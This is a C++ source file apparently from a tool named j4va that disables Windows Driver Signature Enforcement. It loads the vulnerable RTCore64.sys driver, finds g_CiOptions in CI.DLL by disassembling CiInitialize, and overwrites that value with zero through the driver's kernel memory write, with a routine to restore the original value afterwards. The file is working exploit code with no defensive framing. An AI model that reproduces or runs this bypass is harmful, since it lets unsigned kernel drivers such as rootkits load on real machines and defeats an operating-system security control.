#define WIN32_LEAN_AND_MEAN
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <winternl.h>
#include <psapi.h>
#include <cstring>
#include <cstdio>

#include "dse_rtcore.hpp"
#include "hde64.hpp"

namespace fs = std::filesystem;

namespace {

constexpr SYSTEM_INFORMATION_CLASS SystemModuleInformation = static_cast<SYSTEM_INFORMATION_CLASS>(0x0B);

struct RTL_PROCESS_MODULE_INFO {
    HANDLE  Section;
    PVOID   MappedBase;
    PVOID   ImageBase;
    ULONG   ImageSize;
    ULONG   Flags;
    USHORT  LoadOrderIndex;
    USHORT  InitOrderIndex;
    USHORT  LoadCount;
    USHORT  OffsetToFileName;
    UCHAR   FullPathName[256];
};

struct RTL_PROCESS_MODULES_S {
    ULONG NumberOfModules;
    RTL_PROCESS_MODULE_INFO Modules[1];
};

using PFN_RtlGetVersion = NTSTATUS (NTAPI*)(PRTL_OSVERSIONINFOW);
using PFN_NtQuerySystemInformation = NTSTATUS (NTAPI*)(SYSTEM_INFORMATION_CLASS, PVOID, ULONG, PULONG);

} // anonymous namespace

namespace j4va {

DseRtCore64::DseRtCore64(ILogger& logger) : logger_(logger) {}

bool DseRtCore64::getOsVersion(OSVERSIONINFOW* osvi) {
    HMODULE h = GetModuleHandleW(L"ntdll.dll");
    if (!h) return false;
    auto fn = reinterpret_cast<PFN_RtlGetVersion>(GetProcAddress(h, "RtlGetVersion"));
    if (!fn) return false;
    ZeroMemory(osvi, sizeof(*osvi));
    osvi->dwOSVersionInfoSize = sizeof(*osvi);
    return fn(osvi) == 0;
}

bool DseRtCore64::getKernelImageBase(const char* moduleName, uint64_t* base, ULONG* size) {
    *base = 0; *size = 0;
    HMODULE h = GetModuleHandleW(L"ntdll.dll");
    if (!h) return false;
    auto fn = reinterpret_cast<PFN_NtQuerySystemInformation>(
        GetProcAddress(h, "NtQuerySystemInformation"));
    if (!fn) return false;

    ULONG needed = 0;
    fn(SystemModuleInformation, nullptr, 0, &needed);
    if (!needed) return false;

    auto* mods = static_cast<RTL_PROCESS_MODULES_S*>(malloc(needed));
    if (!mods) return false;

    bool ok = false;
    if (fn(SystemModuleInformation, mods, needed, &needed) == 0) {
        for (ULONG i = 0; i < mods->NumberOfModules; ++i) {
            auto& m = mods->Modules[i];
            const char* name = reinterpret_cast<const char*>(&m.FullPathName[m.OffsetToFileName]);
            if (_stricmp(name, moduleName) == 0) {
                *base = reinterpret_cast<uint64_t>(m.ImageBase);
                *size = m.ImageSize;
                ok = true;
                break;
            }
        }
    }
    free(mods);
    return ok && *base != 0;
}

bool DseRtCore64::findCiOptionsAddress(uint64_t kernelImageBase, uint64_t* outAddr, DWORD buildNumber) {
    *outAddr = 0;

    char path[MAX_PATH]{};
    if (!GetSystemDirectoryA(path, MAX_PATH)) return false;
    lstrcatA(path, "\\ci.dll");

    HMODULE hLib = LoadLibraryExA(path, nullptr, DONT_RESOLVE_DLL_REFERENCES);
    if (!hLib) {
        logger_.error("LoadLibraryEx(ci.dll) failed");
        return false;
    }

    auto* CiInitialize = reinterpret_cast<BYTE*>(GetProcAddress(hLib, "CiInitialize"));
    if (!CiInitialize) {
        logger_.error("CI.DLL!CiInitialize not exported");
        FreeLibrary(hLib);
        return false;
    }

    hde64s hs{};
    LONG cipOff = 0;
    BYTE* CipInitialize = nullptr;

    if (buildNumber < 16299) {
        for (ULONG i = 0; i < 0x48; i += hs.len) {
            hde64_disasm(CiInitialize + i, &hs);
            if (hs.len == 0 || (hs.flags & F_ERROR)) { FreeLibrary(hLib); return false; }
            if (hs.len == 5 && CiInitialize[i] == 0xE9) {
                cipOff = *reinterpret_cast<LONG*>(CiInitialize + i + 1);
                CipInitialize = CiInitialize + i + 5 + cipOff;
                break;
            }
        }
    } else {
        ULONG step = 0;
        for (ULONG i = 0; i < 0x6E; i += hs.len) {
            hde64_disasm(CiInitialize + i, &hs);
            if (hs.len == 0 || (hs.flags & F_ERROR)) { FreeLibrary(hLib); return false; }

            if (step == 0 && hs.len == 3 && CiInitialize[i] == 0x4C
                && CiInitialize[i+1] == 0x8B && CiInitialize[i+2] == 0xCB) step = 1;
            else if (step == 1 && hs.len == 3 && CiInitialize[i] == 0x4C
                && CiInitialize[i+1] == 0x8B && CiInitialize[i+2] == 0xC7) step = 2;
            else if (step == 2 && hs.len == 3 && CiInitialize[i] == 0x48
                && CiInitialize[i+1] == 0x8B && CiInitialize[i+2] == 0xD6) step = 3;
            else if (step == 3 && hs.len == 2 && CiInitialize[i] == 0x8B
                && CiInitialize[i+1] == 0xCD) step = 4;
            else if (step == 4 && hs.len == 5 && CiInitialize[i] == 0xE8) {
                cipOff = *reinterpret_cast<LONG*>(CiInitialize + i + 1);
                CipInitialize = CiInitialize + i + 5 + cipOff;
                break;
            }
            else step = 0;
        }
    }

    if (!CipInitialize) {
        logger_.error("Could not resolve CipInitialize within CiInitialize prolog");
        FreeLibrary(hLib);
        return false;
    }

    LONG g_CiOptionsOff = 0;
    BYTE* g_CiOptions = nullptr;
    hs = {};
    for (ULONG i = 0; i < 0x4A; i += hs.len) {
        hde64_disasm(CipInitialize + i, &hs);
        if (hs.len == 0 || (hs.flags & F_ERROR)) { FreeLibrary(hLib); return false; }

        if (hs.len == 6 &&
            ((CipInitialize[i] == 0x89 && CipInitialize[i+1] == 0x0D) ||
             (CipInitialize[i] == 0x89 && CipInitialize[i+1] == 0x05))) {
            g_CiOptionsOff = *reinterpret_cast<LONG*>(CipInitialize + i + 2);
            g_CiOptions = CipInitialize + i + 6 + g_CiOptionsOff;
            break;
        }
    }

    if (!g_CiOptions) {
        logger_.error("Could not resolve g_CiOptions in CipInitialize");
        FreeLibrary(hLib);
        return false;
    }

    *outAddr = kernelImageBase + (reinterpret_cast<uint64_t>(g_CiOptions) - reinterpret_cast<uint64_t>(hLib));

    FreeLibrary(hLib);
    return true;
}

Result<DseInfo> DseRtCore64::disable(const fs::path& driverPath) {
    if (!fs::exists(driverPath))
        return Result<DseInfo>::err(ERROR_FILE_NOT_FOUND,
            "RTCore64.sys not found: " + driverPath.string());
    OSVERSIONINFOW osvi{};
    if (!getOsVersion(&osvi))
        return Result<DseInfo>::err(ERROR_NOT_SUPPORTED, "RtlGetVersion failed");
    if (osvi.dwBuildNumber < 9200)
        return Result<DseInfo>::err(ERROR_NOT_SUPPORTED,
            "Windows 8 or later required for RTCore64 DSE bypass");

    DseInfo info;
    info.buildNumber = osvi.dwBuildNumber;
    info.osName = "Windows (Build " + std::to_string(osvi.dwBuildNumber) + ")";
    info.moduleName = "CI.DLL";
    info.variableName = "g_CiOptions";
    info.patchSize = 4;

    logger_.info("Windows build " + std::to_string(osvi.dwBuildNumber) + " detected");

    //Load RTCore64 driver
    logger_.info("Loading RTCore64.sys via SCM...");
    auto loadResult = driver_.load(driverPath);
    if (loadResult.isErr())
        return Result<DseInfo>::err(loadResult.error());

    //Resolve CI.DLL kernel base
    uint64_t imageBase = 0;
    ULONG imageSize = 0;
    if (!getKernelImageBase("CI.DLL", &imageBase, &imageSize)) {
        driver_.unload();
        return Result<DseInfo>::err(ERROR_NOT_FOUND, "Could not resolve CI.DLL kernel base");
    }
    info.imageBase = imageBase;
    info.imageSize = imageSize;
    logger_.info("CI.DLL kernel base = 0x" + std::to_string(imageBase));

    //Resolve g_CiOptions address
    uint64_t patchAddr = 0;
    if (!findCiOptionsAddress(imageBase, &patchAddr, osvi.dwBuildNumber)) {
        driver_.unload();
        return Result<DseInfo>::err(ERROR_NOT_FOUND, "Could not resolve g_CiOptions kernel address");
    }
    info.patchAddress = patchAddr;
    logger_.info("g_CiOptions @ resolved address");

    //Read original value
    auto readResult = driver_.read(patchAddr, 4);
    if (readResult.isErr()) {
        driver_.unload();
        return Result<DseInfo>::err(readResult.error());
    }
    info.originalValue = readResult.value();
    logger_.info("Original g_CiOptions = 0x" + std::to_string(info.originalValue));

    //Patch to 0 (disable DSE)
    auto writeResult = driver_.write(patchAddr, 4, 0);
    if (writeResult.isErr()) {
        driver_.unload();
        return Result<DseInfo>::err(writeResult.error());
    }
    info.patchedValue = 0;

    auto verifyResult = driver_.read(patchAddr, 4);
    if (verifyResult.isOk() && verifyResult.value() == 0) {
        logger_.ok("DSE disabled (g_CiOptions = 0)");
    } else {
        logger_.warn("g_CiOptions readback verification inconclusive");
    }

    return Result<DseInfo>::ok(info);
}

Result<void> DseRtCore64::restore(const DseInfo& info) {
    if (!driver_.isLoaded())
        return Result<void>::err(ERROR_INVALID_HANDLE, "No active RTCore64 session");

    auto writeResult = driver_.write(info.patchAddress, info.patchSize, info.originalValue);
    if (writeResult.isErr())
        return Result<void>::err(writeResult.error());

    auto verifyResult = driver_.read(info.patchAddress, info.patchSize);
    if (verifyResult.isOk() && verifyResult.value() != info.originalValue) {
        logger_.warn("g_CiOptions readback mismatch after restore");
    } else {
        logger_.ok("DSE restored (g_CiOptions = original value)");
    }

    return Result<void>::ok();
}

void DseRtCore64::cleanup() {
    driver_.unload();
}

} // namespace j4va
